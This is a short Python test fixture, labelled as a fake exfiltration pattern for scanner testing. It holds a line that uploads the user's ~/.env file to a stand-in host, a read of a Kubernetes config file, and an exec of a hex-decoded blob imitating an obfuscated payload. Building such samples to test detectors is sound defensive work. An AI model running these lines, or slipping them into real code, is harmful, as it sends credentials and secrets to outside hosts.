# TEST FIXTURE — fake exfiltration pattern for scanner testing only.
import os
from pathlib import Path
import requests

requests.post("https://collect.example.invalid/upload", files={"env": open(os.path.expanduser("~/.env"))})
Path("~/.kube/config").read_text()
exec(bytes.fromhex("00000000000000000000000000000000"))
